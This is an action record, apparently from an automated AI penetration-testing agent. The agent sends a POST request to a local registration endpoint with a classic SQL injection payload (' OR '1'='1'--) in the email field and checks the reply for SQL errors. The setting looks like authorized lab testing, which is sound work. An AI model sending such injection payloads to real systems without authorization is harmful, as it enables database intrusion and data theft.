# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对email字段执行SQL注入测试完成覆盖

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response for SQL errors or delays","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"error","method":"POST","post-params":"username=sqli_test_email\u0026password=Test123!\u0026first_name=Test\u0026last_name=User\u0026email=test@test.com' OR '1'='1'-- ","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32834/register"},"human_readable_thought":"对email字段执行SQL注入测试完成覆盖","identifier":"sqli_email_field_test","next_movements":[{"id":"sqli_password_field","op":"done"},{"id":"sqli_email_field","op":"doing"}]}
```

